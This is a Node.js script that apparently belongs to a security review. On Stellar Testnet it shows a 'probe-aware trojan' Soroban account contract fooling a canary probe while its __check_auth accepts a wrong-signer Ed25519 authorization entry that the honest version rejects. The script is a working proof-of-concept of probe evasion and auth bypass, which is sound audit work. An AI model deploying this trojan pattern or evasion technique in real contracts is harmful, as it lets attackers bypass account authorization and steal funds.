// Round 4 Fix #1: Live Stellar Testnet proof of Probe-Aware Account Trojan:
// 1. Stage `account_fleet_v2_probe_aware_trojan.wasm` (verify_auth HONEST, __check_auth accepts ANY sig).
// 2. Show `account-fleet-manager::probe_canary` IS FOOLED (returns Ok(unlock_at) on-chain!).
// 3. Exercise the REAL Soroban host `__check_auth` path by invoking `canary.ping()` with a
//    WRONG-SIGNER Ed25519 `SorobanCredentialsAddress` auth entry:
//    - Against `account_fleet_v2_probe_aware_trojan`: SUCCEEDS on-chain (proves auth bypass)!
//    - Against honest `account_fleet_v2`: REJECTED by Soroban host (`Error(Auth, InvalidAction)`)!
const fs = require("node:fs");
const crypto = require("node:crypto");
const assert = require("node:assert/strict");
const {
  rpc,
  Operation,
  Keypair,
  Networks,
  TransactionBuilder,
  Address,
  Contract,
  xdr,
  hash,
  nativeToScVal,
  scValToNative,
} = require("@stellar/stellar-sdk");

const NET = Networks.TESTNET;
const NET_ID = hash(Buffer.from(NET, "utf8"));
const server = new rpc.Server("https://soroban-testnet.stellar.org");
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const scAddr = (a) => new Address(a).toScVal();
const scBytes = (b) => xdr.ScVal.scvBytes(Buffer.from(b));
const scU64 = (n) => nativeToScVal(BigInt(n), { type: "u64" });
const scBool = (b) => xdr.ScVal.scvBool(b);

async function sendOp(label, kp, op, expectReject = false) {
  let tx = new TransactionBuilder(await server.getAccount(kp.publicKey()), { networkPassphrase: NET, fee: "200000" })
    .addOperation(op)
    .setTimeout(120)
    .build();
  const sim = await server.simulateTransaction(tx);
  if (sim.error) {
    if (expectReject) return { rejected: true, error: sim.error.slice(0, 220) };
    throw new Error(`${label} sim error: ${sim.error.slice(0, 260)}`);
  }
  assert(!expectReject, `${label} unexpectedly succeeded`);
  tx = rpc.assembleTransaction(tx, sim).build();
  tx.sign(kp);
  const sent = await server.sendTransaction(tx);
  if (sent.status === "ERROR") throw new Error(`${label} send error`);
  for (let i = 0; i < 45; i++) {
    await sleep(1200);
    const g = await server.getTransaction(sent.hash);
    if (g.status === "NOT_FOUND") continue;
    if (g.status !== "SUCCESS") throw new Error(`${label} status=${g.status}`);
    await sleep(1500);
    return {
      hash: sent.hash,
      ledger: g.ledger,
      retval: g.returnValue ? scValToNative(g.returnValue) : null,
    };
  }
  throw new Error(`${label} timeout`);
}

// Build a REAL SorobanCredentialsAddress auth entry for `canary.ping()` signed by `wrongSigner`
async function invokePingWithWrongSigner(label, sponsor, canaryId, wrongSigner, expectReject) {
  const latest = (await server.getLatestLedger()).sequence;
  const expLedger = latest + 100;
  const nonce = BigInt("0x" + crypto.randomBytes(7).toString("hex"));
  const invocation = new xdr.SorobanAuthorizedInvocation({
    function: xdr.SorobanAuthorizedFunction.sorobanAuthorizedFunctionTypeContractFn(
      new xdr.InvokeContractArgs({
        contractAddress: new Address(canaryId).toScAddress(),
        functionName: "ping",
        args: [],
      })
    ),
    subInvocations: [],
  });
  const preimage = xdr.HashIdPreimage.envelopeTypeSorobanAuthorization(
    new xdr.HashIdPreimageSorobanAuthorization({
      networkId: NET_ID,
      nonce,
      signatureExpirationLedger: expLedger,
      invocation,
    })
  );
  const payloadHash = hash(preimage.toXDR());
  const wrongSig = wrongSigner.sign(payloadHash); // Signed by WRONG key!

  const authEntry = new xdr.SorobanAuthorizationEntry({
    credentials: xdr.SorobanCredentials.sorobanCredentialsAddress(
      new xdr.SorobanAddressCredentials({
        address: new Address(canaryId).toScAddress(),
        nonce,
        signatureExpirationLedger: expLedger,
        signature: xdr.ScVal.scvBytes(Buffer.from(wrongSig)),
      })
    ),
    rootInvocation: invocation,
  });

  const op = Operation.invokeHostFunction({
    func: xdr.HostFunction.hostFunctionTypeInvokeContract(
      new xdr.InvokeContractArgs({
        contractAddress: new Address(canaryId).toScAddress(),
        functionName: "ping",
        args: [],
      })
    ),
    auth: [authEntry],
  });
  return sendOp(label, sponsor, op, expectReject);
}

async function main() {
  const admin = Keypair.random();
  const canaryOwner = Keypair.random();
  const wrongSigner = Keypair.random();
  await fetch(`https://friendbot.stellar.org/?addr=${admin.publicKey()}`);
  await sleep(4500);

  const up = async (f) => (await sendOp(f, admin, Operation.uploadContractWasm({ wasm: fs.readFileSync(f) }))).retval;
  const wV1 = await up("wasm/account_fleet.wasm");
  const wV2Good = await up("wasm/account_fleet_v2.wasm");
  const wV2ProbeAware = await up("wasm/account_fleet_v2_probe_aware_trojan.wasm");
  const wMgr = await up("wasm/account_fleet_manager.wasm");

  const dep = await sendOp(
    "deploy_acct_mgr",
    admin,
    Operation.createCustomContract({
      address: new Address(admin.publicKey()),
      wasmHash: wMgr,
      salt: crypto.randomBytes(32),
      constructorArgs: [
        scAddr(admin.publicKey()),
        scBytes(wV1),
        scU64(0),
        scBytes(Buffer.alloc(1312, 7)),
        scBytes(Buffer.alloc(32, 9)),
        scBytes(Buffer.alloc(32, 5)),
        scBool(false),
      ],
    })
  );
  const mgrId = dep.retval;
  const mgr = new Contract(mgrId);
  const boot = await sendOp("bootstrap_canary", admin, mgr.call("bootstrap_canary", scBytes(crypto.randomBytes(32)), scBytes(canaryOwner.rawPublicKey())));
  const canaryId = boot.retval;

  // 1. Stage probe-aware trojan -> current on-chain `probe_canary` IS FOOLED (passes!)
  const stageTrojan = await sendOp("stage_probe_aware_trojan", admin, mgr.call("stage_canary", scBytes(wV2ProbeAware)));
  const probeFooled = await sendOp("probe_canary_fooled", admin, mgr.call("probe_canary"));

  // 2. Exercise REAL `__check_auth` with wrong-signer auth entry -> SUCCEEDS on trojan (exposes bypass!)
  const trojanWrongSignerTx = await invokePingWithWrongSigner("trojan_real_check_auth_wrong_signer", admin, canaryId, wrongSigner, false);
  assert.equal(trojanWrongSignerTx.retval, 2);

  // 3. Stage honest `account_fleet_v2` -> REAL `__check_auth` with wrong-signer auth entry REJECTED by host!
  const stageGood = await sendOp("stage_good_v2", admin, mgr.call("stage_canary", scBytes(wV2Good)));
  const goodWrongSignerRej = await invokePingWithWrongSigner("good_real_check_auth_wrong_signer_rejected", admin, canaryId, wrongSigner, true);

  const out = {
    network: "Stellar Testnet (Protocol 30)",
    managerId: mgrId,
    canaryAccountId: canaryId,
    txs: {
      deployManager: dep.hash,
      bootstrapCanary: boot.hash,
      stageProbeAwareTrojan: stageTrojan.hash,
      probeCanaryFooled: probeFooled.hash,
      trojanWrongSignerCheckAuthSucceeded: trojanWrongSignerTx.hash,
      stageGoodV2: stageGood.hash,
    },
    goodWrongSignerCheckAuthRejected: goodWrongSignerRej.error,
    conclusion: "On-chain probe_canary (calling verify_auth) was FOOLED by probe-aware trojan; real Soroban host __check_auth with wrong signer SUCCEEDED on trojan and FAILED on honest v2.",
  };
  fs.writeFileSync("probe-aware-account-proof.json", JSON.stringify(out, null, 2) + "\n");
  console.log(JSON.stringify(out, null, 2));
}

main().catch((e) => { console.error(e); process.exit(1); });
